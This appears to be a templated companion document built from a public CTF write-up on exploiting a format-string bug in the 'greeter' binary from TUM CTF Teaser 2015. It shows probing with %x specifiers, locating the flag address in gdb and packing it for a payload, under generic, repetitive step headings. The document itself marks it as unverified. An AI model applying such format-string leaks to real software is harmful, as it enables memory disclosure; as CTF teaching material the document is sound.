# sudhackar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4862B9351C73FE9D`
> Repository: ByteBandits/writeups
> Original path: tum-ctf-teaser-2015/pwn/greeter/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tum-ctf-teaser-2015/pwn/greeter/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Tum CTF Teaser 2015
**Difficulty:** 

## Description

Public tum ctf teaser 2015 write-up for sudhackar.

## Concept

Reproduce the documented solution for sudhackar and recover the flag.

## Objective

Reproduce the documented solution for sudhackar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/5 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, gdb, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file ./greeter
./greeter: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=2657dbbc9fbf7a266d2d963b4644d1c3b44d8304, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
./greeter
Hi, what's your name?
AAAAA
Pwn harder, AAAAA!
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
./greeter
Hi, what's your name?
%x.%x
Pwn harder, b5eeae30.7227d7a0!
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
gdb-peda$ p &flag
$1 = (char (*)[256]) 0x600ca0
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
python -c 'print "%x%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.AAAA"' | ./greeter
Hi, what's your name?
Pwn harder, ffa0b88010c3b7a0.1096f620.10e32700.78252e78.78257825.252e7825.2e78252e.78252e78.252e7825.2e78252e.78252e78.41414141.0.0.0.0.0.0.AAAA!
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
>>> p64(0x600ca0)
'\xa0\x0c`\x00\x00\x00\x00\x00'

## Source

- Repository: `ByteBandits/writeups`
- Path: `tum-ctf-teaser-2015/pwn/greeter/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tum-ctf-teaser-2015/pwn/greeter/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
